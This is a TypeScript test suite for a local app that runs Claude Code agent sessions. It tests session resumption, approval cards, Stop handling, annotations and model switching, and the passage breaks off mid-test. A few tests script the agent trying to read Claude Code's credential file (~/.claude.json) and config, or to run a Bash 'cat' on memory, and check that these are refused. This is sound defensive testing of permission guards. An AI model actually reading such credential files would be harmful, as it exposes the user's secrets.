import { QUOTED_MAIL } from "./test-kit/quoted-mail";
import { afterEach, expect, test } from "bun:test";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, realpathSync, rmSync, utimesSync, writeFileSync } from "node:fs";
import { homedir, tmpdir } from "node:os";
import { join } from "node:path";
import type { HookCallbackMatcher, Options, SDKMessage, SDKUserMessage } from "@anthropic-ai/claude-agent-sdk";
import { Database } from "bun:sqlite";
import { AGENT_KINDS, type AgentReplay, type AgentRun, type AgentStatus, type Annotation, type ClaudeCodeStatus, type ClientEvent, type Message, type ProjectPathLookup, type SessionDetail, type ToolFrame } from "@real-bot/protocol";
import { claudeProjectKey } from "./claude-code/memory-dir";
import type { ClaudeCommandList } from "./claude-code/commands";
import type { ClaudeContextWindowProbe } from "./claude-code/context-window";
import type { ClaudeModelList } from "./claude-code/models";
import type { ClaudeCodeProbe } from "./claude-code/probe";
import { ulid } from "./ids";
import { createLocalApi } from "./local-api";
import type { ProjectQuery } from "./project-runner";
import { validateBusiness } from "./remote/routes";
import { sha256 } from "./request-digest";
import { memoryKeyStore } from "./secrets";
import { Store } from "./store";
import { migrateProjectSessions } from "./store/project-sessions";

const closes: Array<() => Promise<void> | void> = [];
afterEach(async () => { while (closes.length) await closes.pop()!(); });

const signedIn = { path: "/usr/local/bin/claude", version: "2.1.304", logged_in: true, accounts: [] } as unknown as ClaudeCodeStatus;
const probe: ClaudeCodeProbe = { last: () => signedIn, current: async () => signedIn, detect: async () => signedIn };

/** What one run of Claude Code does with the lines it is sent: `say` answers each with a result. */
type UseTool = (name: string, input: Record<string, unknown>, call?: { id?: string; agentId?: string; mode?: string }) => Promise<boolean>;
type Step = (ctx: { line: string; options: Options; useTool: UseTool }) => Promise<string>;
/** What the runner asked of Claude Code: each run's options, the lines, mid-run switches and the answers to its asks. */
type Seen = {
  options: Options[]; lines: string[]; closed: number; models: Array<string | null>; efforts: Array<string | null>; modes: string[];
  verdicts: Array<{ name: string; behavior: string; message?: string; updatedPermissions?: unknown }>;
  /** What each `AskUserQuestion` was answered with (`updatedInput.answers`). */
  answers: unknown[];
};

function scripted(seen: Seen, step: Step, ownSession = "own-1", preface: (line: string) => SDKMessage[] = () => []): ProjectQuery {
  let tool = 0;
  return ({ prompt, options }) => {
    seen.options.push(options);
    const hooks = (options.hooks ?? {}) as Record<string, HookCallbackMatcher[]>;
    const runHook = async (event: string, input: Record<string, unknown>, id: string) => {
      let decision: unknown = {};
      for (const matcher of hooks[event] ?? []) {
        for (const hook of matcher.hooks) decision = await hook({ hook_event_name: event, session_id: "s", transcript_path: "/dev/null", cwd: options.cwd, ...input } as never, id, { signal: new AbortController().signal });
      }
      return decision as { hookSpecificOutput?: { permissionDecision?: string } };
    };
    const useTool: UseTool = async (name, input, call = {}) => {
      const id = call.id ?? `toolu_${++tool}`;
      const agent = { ...(call.agentId ? { agent_id: call.agentId } : {}), ...(call.mode ? { permission_mode: call.mode } : {}) };
      const pre = await runHook("PreToolUse", { tool_name: name, tool_input: input, tool_use_id: id, ...agent }, id);
      const decision = pre.hookSpecificOutput?.permissionDecision ?? "ask";
      if (decision === "deny") return false;
      if (decision === "ask") {
        const verdict = await options.canUseTool!(name, input, { signal: new AbortController().signal, toolUseID: id, requestId: id } as never);
        if (verdict) seen.verdicts.push({ name, behavior: verdict.behavior, ...(verdict.behavior === "deny" ? { message: verdict.message } : { updatedPermissions: verdict.updatedPermissions }) });
        if (verdict?.behavior === "allow" && name === "AskUserQuestion") seen.answers.push((verdict.updatedInput as { answers?: unknown } | undefined)?.answers);
        if (!verdict || verdict.behavior === "deny") return false;
      }
      await runHook("PostToolUse", { tool_name: name, tool_input: input, tool_response: "ok", tool_use_id: id, ...agent }, id);
      return true;
    };
    let closed = false;
    const generator = (async function* (): AsyncGenerator<SDKMessage> {
      yield { type: "system", subtype: "init", session_id: ownSession, model: "claude-sonnet-5", uuid: crypto.randomUUID() } as unknown as SDKMessage;
      for await (const message of prompt as AsyncIterable<SDKUserMessage>) {
        if (closed) break;
        // A picture reads as its type, so a test can say what went with the words.
        const content = message.message.content;
        const line = typeof content === "string" ? content : content
          .map((part) => (part.type === "text" ? part.text : part.type === "image" && part.source.type === "base64" ? `[${part.source.media_type}]` : `[${part.type}]`))
          .join("\n");
        seen.lines.push(line);
        yield* preface(line);
        const reply = await step({ line, options, useTool });
        yield { type: "result", subtype: "success", result: reply, is_error: false, session_id: ownSession, uuid: crypto.randomUUID() } as unknown as SDKMessage;
      }
    })();
    return Object.assign(generator, {
      close: () => { closed = true; seen.closed += 1; },
      setModel: async (model?: string) => { seen.models.push(model ?? null); },
      applyFlagSettings: async (settings: { effortLevel?: string | null }) => { seen.efforts.push(settings.effortLevel ?? null); },
      setPermissionMode: async (mode: string) => { seen.modes.push(mode); },
    });
  };
}

function start(step: Step, opts: { ownSession?: string; preface?: (line: string) => SDKMessage[]; claudeModels?: ClaudeModelList; claudeContextWindow?: ClaudeContextWindowProbe; claudeCommands?: ClaudeCommandList; query?: ProjectQuery; status?: ClaudeCodeStatus; claudeCode?: ClaudeCodeProbe; agents?: import("./agents/status").AgentProbe; agentDescribe?: (runner: Exclude<keyof typeof AGENT_KINDS, "claude_code">, custom: { id: string; name: string } | null) => Promise<AgentStatus> } = {}) {
  const dir = realpathSync(mkdtempSync(join(tmpdir(), "project-session-")));
  const store = new Store({ endpointKey: memoryKeyStore() });
  const seen: Seen = { options: [], lines: [], closed: 0, models: [], efforts: [], modes: [], verdicts: [], answers: [] };
  const claudeCode: ClaudeCodeProbe = opts.claudeCode ?? (opts.status ? { last: () => opts.status!, current: async () => opts.status!, detect: async () => opts.status! } : probe);
  const api = createLocalApi({ store, token: "project-test", schedule: false, claudeCode, projectQuery: opts.query ?? scripted(seen, step, opts.ownSession, opts.preface),
    ...(opts.agents ? { agents: opts.agents } : {}),
    ...(opts.agentDescribe ? { agentDescribe: opts.agentDescribe } : {}),
    ...(opts.claudeModels ? { claudeModels: opts.claudeModels } : {}),
    ...(opts.claudeContextWindow ? { claudeContextWindow: opts.claudeContextWindow } : {}),
    ...(opts.claudeCommands ? { claudeCommands: opts.claudeCommands } : {}) });
  const events: ClientEvent[] = [];
  api.subscribeSync((frame) => { if (frame.type === "event") events.push(frame.payload); });
  const server = Bun.serve({ hostname: "127.0.0.1", port: 0, fetch: api.fetch, websocket: api.websocket });
  closes.push(async () => { api.projects.close(); await api.projects.idle(); await api.engine.close(); store.close(); await server.stop(true); rmSync(dir, { recursive: true, force: true }); });
  const origin = `http://${server.hostname}:${server.port}`;
  const headers = { Authorization: "Bearer project-test", "Content-Type": "application/json" };
  const call = async <T>(method: string, path: string, body?: unknown): Promise<{ status: number; body: T }> => {
    const response = await fetch(`${origin}${path}`, { method, headers: { ...headers, ...(method === "GET" ? {} : { "Idempotency-Key": ulid() }) }, body: body === undefined ? undefined : JSON.stringify(body) });
    const text = await response.text();
    return { status: response.status, body: (text ? JSON.parse(text) : null) as T };
  };
  const say = async (sessionId: string, body: string) => call<{ id: string }>("POST", `/v1/sessions/${sessionId}/messages`, { body });
  const run = async (sessionId: string) => (await call<{ run: AgentRun | null }>("GET", `/v1/project-sessions/${sessionId}/run`)).body.run;
  const until = async (check: () => Promise<boolean> | boolean) => {
    for (let i = 0; i < 200; i += 1) {
      if (await check()) return;
      await Bun.sleep(10);
    }
    throw new Error("timed out");
  };
  const lines = (sessionId: string) => store.db
    .query<{ kind: string; author: string; body: string }, [string]>(`SELECT kind, author, body FROM messages WHERE session_id = ? ORDER BY created_at, id`).all(sessionId);
  return { store, api, dir, seen, events, call, say, run, until, lines, origin, headers };
}

test("a new project session: Claude Code runs in its directory as in the terminal, and later lines resume its own session", async () => {
  const h = start(async ({ line }) => `答：${line}`);
  const made = await h.call<SessionDetail>("POST", "/v1/project-sessions", { dir: h.dir });
  expect(made.status).toBe(201);
  expect(made.body).toMatchObject({ kind: "project", name: null, project_dir: h.dir, project_agent: "claude_code" });
  const id = made.body.id;

  await h.say(id, "看看这个项目的结构");
  await h.until(async () => (await h.run(id))?.status === "completed");
  const first = h.seen.options[0]!;
  expect(first.cwd).toBe(h.dir);
  expect(first.persistSession).toBe(true);
  expect(first.resume).toBeUndefined();
  expect(first.settingSources).toEqual(["user", "project", "local"]);
  expect(first.systemPrompt).toEqual({ type: "preset", preset: "claude_code" });
  // Its own questions are cards of yours (ADR 0095 addendum 2026-11-17).
  expect(first.tools).toContain("AskUserQuestion");
  expect(first.disallowedTools ?? []).not.toContain("AskUserQuestion");
  expect(h.lines(id)).toEqual([
    { kind: "user", author: "user", body: "看看这个项目的结构" },
    { kind: "bot", author: "agent", body: "答：看看这个项目的结构" },
  ]);
  // Named by your first line; the agent's own session is what later runs resume.
  expect(h.store.getSession(id)).toMatchObject({ name: "看看这个项目的结构", project_agent_session: "own-1" });

  await h.say(id, "再说一遍");
  await h.until(() => h.seen.options.length === 2 && h.lines(id).length === 4);
  expect(h.seen.options[1]!.resume).toBe("own-1");
  expect(h.seen.options[1]!.forkSession).toBe(false);
  // Only the new line is sent: Claude Code keeps the history itself.
  expect(h.seen.lines).toEqual(["看看这个项目的结构", "再说一遍"]);
  // No Bot's machinery ran: no turn, no Bot.
  expect(h.store.db.query<{ n: number }, []>(`SELECT COUNT(*) AS n FROM turns`).get()?.n).toBe(0);
  expect(h.events.some((event) => event.event === "agent_run.upsert" && event.status === "completed")).toBe(true);
});

test("an imported session branches off the terminal session on its first run", async () => {
  const h = start(async () => "PELICAN-42");
  const account = mkdtempSync(join(tmpdir(), "project-account-"));
  closes.push(() => rmSync(account, { recursive: true, force: true }));
  const project = join(account, "projects", "-work-app");
  mkdirSync(project, { recursive: true });
  writeFileSync(join(project, "src-1.jsonl"), [
    { type: "user", uuid: "u1", parentUuid: null, cwd: h.dir, entrypoint: "cli", timestamp: "2026-10-19T10:00:00.000Z", message: { role: "user", content: "记住代号 PELICAN-42" } },
    { type: "assistant", uuid: "a1", parentUuid: "u1", cwd: h.dir, entrypoint: "cli", timestamp: "2026-10-19T10:01:00.000Z", message: { role: "assistant", content: [{ type: "text", text: "好" }] } },
  ].map((entry) => JSON.stringify(entry)).join("\n"));
  h.store.setClaudeCodeConfigDirs([account]);
  const made = await h.call<SessionDetail>("POST", "/v1/project-sessions", { import: { session_id: "src-1", config_dir: account } });
  expect(made.status).toBe(201);
  expect(made.body).toMatchObject({ project_dir: h.dir, project_source: "src-1", project_config_dir: account, name: "记住代号 PELICAN-42" });
  await h.say(made.body.id, "代号是什么");
  await h.until(async () => (await h.run(made.body.id))?.status === "completed");
  expect(h.seen.options[0]).toMatchObject({ resume: "src-1", forkSession: true, cwd: h.dir });
  expect(h.lines(made.body.id).map((row) => row.body).slice(0, 2)).toEqual(["记住代号 PELICAN-42", "好"]);
  expect(h.lines(made.body.id).at(-1)?.body).toBe("PELICAN-42");

  expect((await h.call("POST", "/v1/project-sessions", { import: { session_id: "src-1", config_dir: "/elsewhere" } })).status).toBe(422);
  expect((await h.call("POST", "/v1/project-sessions", { import: { session_id: "missing", config_dir: account } })).status).toBe(404);
  expect((await h.call("POST", "/v1/project-sessions", { dir: "relative/path" })).status).toBe(422);
});

test("under ask first a write waits on the run's card; approving lets it run, denying reaches Claude Code", async () => {
  const outcomes: boolean[] = [];
  const h = start(async ({ useTool, options }) => {
    outcomes.push(await useTool("Write", { file_path: join(options.cwd!, "a.txt"), content: "x" }));
    return "写好了";
  });
  h.store.patchSettings({ permission_mode: "ask_first" });
  const made = await h.call<SessionDetail>("POST", "/v1/project-sessions", { dir: h.dir });
  const id = made.body.id;

  await h.say(id, "写个文件");
  await h.until(async () => (await h.run(id))?.status === "waiting_approval");
  const waiting = (await h.run(id))!;
  expect(waiting.approval?.summary).toContain("a.txt");
  expect(waiting.activity).toContain("Write");
  expect((await h.call<AgentRun>("POST", `/v1/agent-runs/${waiting.id}/approve`)).status).toBe(200);
  await h.until(async () => (await h.run(id))?.status === "completed");

  await h.say(id, "再写一个");
  await h.until(async () => (await h.run(id))?.status === "waiting_approval");
  await h.call("POST", `/v1/agent-runs/${(await h.run(id))!.id}/deny`);
  await h.until(async () => (await h.run(id))?.status === "completed");
  expect(outcomes).toEqual([true, false]);
});

test("two calls asking at once each get their card, one after the other; neither is lost", async () => {
  let outcomes: boolean[] = [];
  const h = start(async ({ useTool, options }) => {
    // Claude Code runs independent tools in parallel, so it can ask about two at once.
    outcomes = await Promise.all([
      useTool("Write", { file_path: join(options.cwd!, "a.txt"), content: "x" }),
      useTool("Write", { file_path: join(options.cwd!, "b.txt"), content: "y" }),
    ]);
    return "写好了";
  });
  h.store.patchSettings({ permission_mode: "ask_first" });
  const id = (await h.call<SessionDetail>("POST", "/v1/project-sessions", { dir: h.dir })).body.id;
  await h.say(id, "写两个文件");
  await h.until(async () => (await h.run(id))?.status === "waiting_approval");
  const first = (await h.run(id))!;
  expect(first.approval?.summary).toContain("a.txt");
  await h.call("POST", `/v1/agent-runs/${first.id}/approve`);
  // The second one's card comes up instead of the run going on without an answer.
  await h.until(async () => (await h.run(id))?.approval?.summary?.includes("b.txt") === true);
  expect((await h.run(id))!.status).toBe("waiting_approval");
  await h.call("POST", `/v1/agent-runs/${first.id}/deny`);
  await h.until(async () => (await h.run(id))?.status === "completed");
  expect(outcomes).toEqual([true, false]);
});

test("Stop answers every call still asking, so none is left waiting", async () => {
  let settled = 0;
  const h = start(async ({ useTool, options }) => {
    await Promise.all([
      useTool("Write", { file_path: join(options.cwd!, "a.txt"), content: "x" }).then(() => settled++),
      useTool("Write", { file_path: join(options.cwd!, "b.txt"), content: "y" }).then(() => settled++),
    ]);
    return "好";
  });
  h.store.patchSettings({ permission_mode: "ask_first" });
  const id = (await h.call<SessionDetail>("POST", "/v1/project-sessions", { dir: h.dir })).body.id;
  await h.say(id, "写两个文件");
  await h.until(async () => (await h.run(id))?.status === "waiting_approval");
  await h.call("POST", `/v1/agent-runs/${(await h.run(id))!.id}/stop`);
  await h.until(() => settled === 2);
  expect((await h.run(id))!.status).toBe("stopped");
});

test("read-only refuses a write with no card, and Claude Code's credentials are refused in any mode", async () => {
  const outcomes: boolean[] = [];
  const h = start(async ({ useTool, options }) => {
    outcomes.push(await useTool("Write", { file_path: join(options.cwd!, "a.txt"), content: "x" }));
    outcomes.push(await useTool("Read", { file_path: join(process.env.HOME ?? "/", ".claude.json") }));
    return "好";
  });
  h.store.patchSettings({ permission_mode: "read_only" });
  const id = (await h.call<SessionDetail>("POST", "/v1/project-sessions", { dir: h.dir })).body.id;
  await h.say(id, "写个文件");
  await h.until(async () => (await h.run(id))?.status === "completed");
  expect(outcomes).toEqual([false, false]);
});

test("Claude Code's memory of the project opens with its file tools, by the mode; its transcripts and other projects' memory are read, never written, and a command stays out", async () => {
  const outcomes: boolean[] = [];
  const projects = join(process.env.CLAUDE_CONFIG_DIR?.trim() || join(homedir(), ".claude"), "projects");
  const h = start(async ({ useTool, options }) => {
    const memory = join(projects, claudeProjectKey(options.cwd!), "memory");
    outcomes.push(await useTool("Read", { file_path: join(memory, "product_test_account.md") }));
    outcomes.push(await useTool("Write", { file_path: join(memory, "new.md"), content: "x" }));
    outcomes.push(await useTool("Read", { file_path: join(memory, "..", "own-1.jsonl") }));
    outcomes.push(await useTool("Read", { file_path: join(projects, "-somewhere-else", "memory", "MEMORY.md") }));
    outcomes.push(await useTool("Bash", { command: `cat ${join(memory, "MEMORY.md")}` }));
    outcomes.push(await useTool("Read", { file_path: join(projects, "..", "settings.json") }));
    return "好";
  });
  h.store.patchSettings({ permission_mode: "read_only" });
  const id = (await h.call<SessionDetail>("POST", "/v1/project-sessions", { dir: h.dir })).body.id;
  await h.say(id, "看看记忆");
  await h.until(async () => (await h.run(id))?.status === "completed");
  expect(outcomes).toEqual([true, false, true, true, false, false]);
});

test("Stop ends a run waiting on you; your next line starts a new one", async () => {
  let calls = 0;
  const h = start(async ({ useTool, options }) => {
    calls += 1;
    if (calls === 1) await useTool("Write", { file_path: join(options.cwd!, "a.txt"), content: "x" });
    return "好";
  });
  h.store.patchSettings({ permission_mode: "ask_first" });
  const id = (await h.call<SessionDetail>("POST", "/v1/project-sessions", { dir: h.dir })).body.id;
  await h.say(id, "写个文件");
  await h.until(async () => (await h.run(id))?.status === "waiting_approval");
  const stopped = await h.call<AgentRun>("POST", `/v1/agent-runs/${(await h.run(id))!.id}/stop`);
  expect(stopped.body.status).toBe("stopped");
  await h.api.projects.idle();
  expect(h.seen.closed).toBe(1);
  await h.say(id, "算了，说句话就行");
  await h.until(async () => (await h.run(id))?.status === "completed");
  expect(h.lines(id).at(-1)).toEqual({ kind: "bot", author: "agent", body: "好" });
});

/** Words Claude Code says beside its work, as an assistant message of its own. */
const narration = (text: string) => ({ type: "assistant", parent_tool_use_id: null, uuid: crypto.randomUUID(), session_id: "own-1",
  message: { id: `msg_${crypto.randomUUID()}`, role: "assistant", model: "claude-sonnet-5", content: [{ type: "text", text }] } }) as unknown as SDKMessage;

test("Stop keeps what it had said as its line, ahead of your next one", async () => {
  let calls = 0;
  const h = start(async ({ useTool, options }) => {
    calls += 1;
    if (calls === 1) await useTool("Write", { file_path: join(options.cwd!, "a.txt"), content: "x" });
    return "好";
  }, { preface: (line) => (line === "写个文件" ? [narration("先看看目录结构。"), narration("要在根目录写 a.txt。")] : []) });
  h.store.patchSettings({ permission_mode: "ask_first" });
  const id = (await h.call<SessionDetail>("POST", "/v1/project-sessions", { dir: h.dir })).body.id;
  await h.say(id, "写个文件");
  await h.until(async () => (await h.run(id))?.status === "waiting_approval");
  expect((await h.run(id))!.partial).toBe("先看看目录结构。\n\n要在根目录写 a.txt。");
  const stopped = await h.call<AgentRun>("POST", `/v1/agent-runs/${(await h.run(id))!.id}/stop`);
  expect(stopped.body).toMatchObject({ status: "stopped", partial: null });
  // On the record the moment Stop answers, before a line you send right after it.
  expect(h.lines(id)).toEqual([
    { kind: "user", author: "user", body: "写个文件" },
    { kind: "bot", author: "agent", body: "先看看目录结构。\n\n要在根目录写 a.txt。" },
  ]);
  await h.say(id, "算了");
  await h.until(async () => (await h.run(id))?.status === "completed");
  expect(h.lines(id).map((line) => line.body)).toEqual(["写个文件", "先看看目录结构。\n\n要在根目录写 a.txt。", "算了", "好"]);
});

test("a run that fails keeps what it had said, then says why", async () => {
  const h = start(async () => { throw new Error("boom"); }, { preface: () => [narration("先跑一下测试。")] });
  const id = (await h.call<SessionDetail>("POST", "/v1/project-sessions", { dir: h.dir })).body.id;
  await h.say(id, "跑测试");
  await h.until(async () => (await h.run(id))?.status === "failed");
  expect(h.lines(id)).toEqual([
    { kind: "user", author: "user", body: "跑测试" },
    { kind: "bot", author: "agent", body: "先跑一下测试。" },
    { kind: "system", author: "app", body: "Claude Code 出错停下了：Error: boom" },
  ]);
});

test("a line sent while a run is going goes into that run", async () => {
  let release!: () => void;
  const gate = new Promise<void>((resolve) => { release = resolve; });
  const h = start(async ({ line }) => {
    if (line === "第一句") await gate;
    return `答：${line}`;
  });
  const id = (await h.call<SessionDetail>("POST", "/v1/project-sessions", { dir: h.dir })).body.id;
  await h.say(id, "第一句");
  await h.until(() => h.seen.lines.length === 1);
  await h.say(id, "第二句");
  release();
  await h.until(async () => (await h.run(id))?.status === "completed");
  expect(h.seen.options).toHaveLength(1);
  expect(h.lines(id).filter((row) => row.kind === "bot").map((row) => row.body)).toEqual(["答：第一句", "答：第二句"]);
});

test("a line's pictures reach Claude Code as images ahead of its words; any other file by its path", async () => {
  const h = start(async ({ line }) => `答：${line}`);
  const ws = realpathSync(mkdtempSync(join(tmpdir(), "project-session-ws-")));
  closes.push(() => rmSync(ws, { recursive: true, force: true }));
  expect((await h.call("PATCH", "/v1/settings", { workspace_path: ws })).status).toBe(200);
  const id = (await h.call<SessionDetail>("POST", "/v1/project-sessions", { dir: h.dir })).body.id;
  const post = async (body: string, files: File[], extra: Record<string, string> = {}) => {
    const form = new FormData();
    form.append("body", body);
    for (const file of files) form.append("files", file);
    for (const [key, value] of Object.entries(extra)) form.append(key, value);
    const response = await fetch(`${h.origin}/v1/sessions/${id}/messages`, { method: "POST", headers: { Authorization: "Bearer project-test", "Idempotency-Key": ulid() }, body: form });
    return { status: response.status, body: (await response.json()) as { attachments: Array<{ workspace_relpath: string }> } };
  };
  const png = () => new File([new Uint8Array([0x89, 0x50, 0x4e, 0x47, 1, 2, 3])], "image.png", { type: "image/png" });

  const first = await post("这是什么颜色", [png()]);
  expect(first.status).toBe(201);
  await h.until(async () => (await h.run(id))?.status === "completed");
  expect(h.seen.lines).toEqual(["[image/png]\n这是什么颜色"]);

  // A picture alone carries no empty text with it; a file Claude Code cannot look at goes by where it is.
  const second = await post("", [png(), new File([new Uint8Array([1, 2])], "notes.txt", { type: "text/plain" })]);
  expect(second.status).toBe(201);
  await h.until(() => h.seen.lines.length === 2);
  const notes = join(ws, second.body.attachments[1]!.workspace_relpath);
  expect(existsSync(notes)).toBe(true);
  expect(h.seen.lines[1]).toBe(`[image/png]\n附件：${notes}`);
  await h.until(async () => (await h.run(id))?.status === "completed");

  // Your first line named the session; a line of pictures alone names nothing.
  expect(h.store.getSession(id).name).toBe("这是什么颜色");
  // Quotes and workspace paths are a Bot conversation's.
  expect((await h.call("POST", `/v1/sessions/${id}/messages`, { body: "看这个", paths: ["notes.md"] })).status).toBe(422);
});

test("annotations in a project session hang on the agent's line and go out as your next line, each spelled out for Claude Code with its crop", async () => {
  const h = start(async ({ line }) => `答：${line.split("\n")[0]}`);
  const id = (await h.call<SessionDetail>("POST", "/v1/project-sessions", { dir: h.dir })).body.id;
  const code = "const a = 1;\nconst b = 2;\n";
  mkdirSync(join(h.dir, "src"));
  const file = join(h.dir, "src", "a.ts");
  writeFileSync(file, code);
  await h.say(id, "看看 src/a.ts");
  await h.until(async () => (await h.run(id))?.status === "completed");
  const reply = h.store.db.query<{ id: string }, [string]>(`SELECT id FROM messages WHERE session_id = ? AND author = 'agent'`).get(id)!;
  const draft = (overrides: Record<string, unknown> = {}) => ({
    target_message_id: reply.id,
    relpath: file,
    anchor_kind: "text_range",
    anchor: { start_line: 2, start_col: 1, end_line: 2, end_col: 13, quote: "const b = 2;", prefix: "const a = 1;\n", suffix: "\n" },
    content_sha256: sha256(new TextEncoder().encode(code)),
    body: "这里改成 let",
    ...overrides,
  });

  // No Bot: it hangs on the agent's line, in this session, keyed by the file's absolute path.
  const first = await h.call<Annotation>("POST", "/v1/annotations", draft());
  expect(first.status).toBe(201);
  expect(first.body).toMatchObject({ status: "draft", bot_id: null, session_id: id, target_session_id: id, relpath: file, file_key: realpathSync(file) });
  const png = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 1, 2, 3, 4]);
  const second = await h.call<Annotation>("POST", "/v1/annotations", draft({ body: "第二行也看看", crop: { mime: "image/png", base64: png.toString("base64") } }));
  expect(second.status).toBe(201);

  // Only a file inside this session's directory, named absolute: not the workspace's, not elsewhere.
  const elsewhere = realpathSync(mkdtempSync(join(tmpdir(), "project-session-other-")));
  closes.push(() => rmSync(elsewhere, { recursive: true, force: true }));
  writeFileSync(join(elsewhere, "a.ts"), code);
  for (const relpath of ["src/a.ts", join(elsewhere, "a.ts"), join(h.dir, "src"), join(h.dir, "missing.ts"), `${h.dir}/../${elsewhere.split("/").at(-1)}/a.ts`]) {
    expect((await h.call("POST", "/v1/annotations", draft({ relpath }))).status).toBe(422);
  }
  // The preview finds them by the path it opened; a Bot's `read_file` never counts them.
  const listed = await h.call<{ items: Annotation[] }>("GET", `/v1/annotations?relpath=${encodeURIComponent(file)}`);
  expect(listed.body.items.map((row) => row.id)).toEqual([first.body.id, second.body.id]);
  expect(listed.body.items[0]!.stale).toBeNull();

  const sent = await h.call<{ message: Message; annotations: Annotation[] }>("POST", "/v1/annotations/send", { session_id: id, body: "按这两条改", annotation_ids: [first.body.id, second.body.id] });
  expect(sent.status).toBe(201);
  // Your line, as one typed in the composer: no quote, no @.
  expect(sent.body.message).toMatchObject({ session_id: id, kind: "user", body: "按这两条改", parent_id: null });
  expect(sent.body.annotations.map((row) => row.status)).toEqual(["open", "open"]);
  expect(h.store.openAnnotationCount(file)).toBe(0);
  await h.until(() => h.seen.lines.length === 2);
  await h.until(async () => (await h.run(id))?.status === "completed");
  const read = h.seen.lines[1]!;
  expect(read.startsWith("[image/png]\n按这两条改\n\n（下面是我在文件上写的批注")).toBe(true);
  expect(read).toContain(`[批注 1/2] ${file} · 文本`);
  expect(read).toContain("引文：const b = 2;");
  expect(read).toContain("意见：这里改成 let");
  expect(read).toContain(`[批注 2/2] ${file} · 文本`);
  expect(read).toContain("（附区域裁图）");
  // No Bot's id or name: the agent has no tool that takes one.
  expect(read).not.toContain("id=");
  expect(h.store.db.query<{ n: number }, []>(`SELECT COUNT(*) AS n FROM turns`).get()?.n).toBe(0);

  // Only you mark it handled; the file changing shows on it.
  expect(() => h.store.resolveAnnotationByBot(first.body.id, "some-bot", "改了")).toThrow();
  expect((await h.call<Annotation>("PATCH", `/v1/annotations/${first.body.id}`, { status: "resolved" })).body).toMatchObject({ status: "resolved", resolved_by: "user" });
  writeFileSync(file, "// top\nconst a = 1;\nconst b = 2;\n");
  expect((await h.call<Annotation>("GET", `/v1/annotations/${second.body.id}`)).body.stale).toMatchObject({ kind: "moved", start_line: 3 });

  // A batch with nothing added is the annotations alone.
  const third = (await h.call<Annotation>("POST", "/v1/annotations", draft({ content_sha256: sha256(readFileSync(file)), anchor: { start_line: 1, start_col: 1, end_line: 1, end_col: 7, quote: "// top", prefix: "", suffix: "\n" }, body: "删掉" }))).body;
  const bare = await h.call<{ message: Message }>("POST", "/v1/annotations/send", { session_id: id, body: "", annotation_ids: [third.id] });
  expect(bare.body.message.body).toBe("");
  await h.until(() => h.seen.lines.length === 3);
  expect(h.seen.lines[2]!.startsWith("（下面是我在文件上写的批注")).toBe(true);
  expect(h.seen.lines[2]).toContain("意见：删掉");
  await h.until(async () => (await h.run(id))?.status === "completed");

  // Clearing the session takes its annotations with it.
  expect((await h.call("POST", `/v1/sessions/${id}/clear`, {})).status).toBe(204);
  expect(h.store.db.query<{ n: number }, []>(`SELECT COUNT(*) AS n FROM annotations`).get()?.n).toBe(0);
});

test("an annotation on a Bot's line still takes workspace files only, and a project's agent line only its own directory's", async () => {
  const h = start(async () => "好");
  const ws = realpathSync(mkdtempSync(join(tmpdir(), "project-session-ws-")));
  closes.push(() => rmSync(ws, { recursive: true, force: true }));
  await h.store.patchSettings({ workspace_path: ws, endpoint_base_url: "https://fixture.invalid/v1", endpoint_api_key: "fixture", endpoint_models: ["fixture"], endpoint_default_model: "fixture" });
  writeFileSync(join(h.dir, "a.md"), "x\n");
  const created = h.store.createBot({ name: "Writer", duties: "write", boundaries: "none", model: "fixture", thinking_level: "low" });
  const delivery = h.store.insertMessage({ sessionId: created.direct_session.id, kind: "bot", author: created.bot.id, body: "看看" });
  const body = { target_message_id: delivery.id, relpath: join(h.dir, "a.md"), anchor_kind: "text_range", anchor: { start_line: 1, start_col: 1, end_line: 1, end_col: 2, quote: "x", prefix: "", suffix: "\n" }, content_sha256: sha256(new TextEncoder().encode("x\n")), body: "?" };
  // A project's file is not a Bot's to change.
  expect((await h.call("POST", "/v1/annotations", body)).status).toBe(422);
  // Another project's agent line does not take this project's file.
  const other = realpathSync(mkdtempSync(join(tmpdir(), "project-session-other-")));
  closes.push(() => rmSync(other, { recursive: true, force: true }));
  const otherId = (await h.call<SessionDetail>("POST", "/v1/project-sessions", { dir: other })).body.id;
  const line = h.store.insertAgentLine(otherId, { kind: "bot", body: "好" });
  expect((await h.call("POST", "/v1/annotations", { ...body, target_message_id: line.id })).status).toBe(422);
});

test("Claude Code missing fails the run with a line that says so", async () => {
  const h = start(async () => "never");
  const id = (await h.call<SessionDetail>("POST", "/v1/project-sessions", { dir: join(h.dir, "gone") })).body.id;
  await h.say(id, "你好");
  await h.until(async () => (await h.run(id))?.status === "failed");
  expect((await h.run(id))?.error).toContain("已经不在了");
  expect(h.lines(id).at(-1)?.kind).toBe("system");
});

test("a sessions table from before project sessions is rebuilt with every row kept", () => {
  const db = new Database(":memory:");
  db.run(`CREATE TABLE sessions (id TEXT PRIMARY KEY, kind TEXT NOT NULL CHECK (kind IN ('direct', 'group')), name TEXT, created_at TEXT NOT NULL, updated_at TEXT NOT NULL)`);
  db.run(`CREATE TABLE messages (id TEXT PRIMARY KEY, session_id TEXT NOT NULL REFERENCES sessions (id))`);
  db.run(`CREATE INDEX sessions_by_name ON sessions (name)`);
  db.run(`INSERT INTO sessions VALUES ('s1', 'group', 'G', 't', 't')`);
  db.run(`INSERT INTO messages VALUES ('m1', 's1')`);
  migrateProjectSessions(db);
  migrateProjectSessions(db);
  expect(db.query(`SELECT id, kind, name FROM sessions`).all()).toEqual([{ id: "s1", kind: "group", name: "G" }]);
  db.run(`INSERT INTO sessions (id, kind, created_at, updated_at, project_dir) VALUES ('s2', 'project', 't', 't', '/work')`);
  expect(db.query(`SELECT name FROM sqlite_master WHERE name = 'sessions_by_name'`).get()).toEqual({ name: "sessions_by_name" });
  expect(db.query(`PRAGMA foreign_key_check`).all()).toEqual([]);
});

test("a session's model: each run asks for it, a run going now switches, and null goes back to your settings", async () => {
  let release!: () => void;
  const gate = new Promise<void>((resolve) => { release = resolve; });
  const h = start(async ({ line }) => {
    if (line === "慢一点") await gate;
    return `答：${line}`;
  });
  const id = (await h.call<SessionDetail>("POST", "/v1/project-sessions", { dir: h.dir })).body.id;
  expect((await h.call<SessionDetail>("PATCH", `/v1/project-sessions/${id}`, { model: "a b" })).status).toBe(422);
  expect((await h.call<SessionDetail>("PATCH", `/v1/project-sessions/${ulid()}`, { model: "opus" })).status).toBe(404);

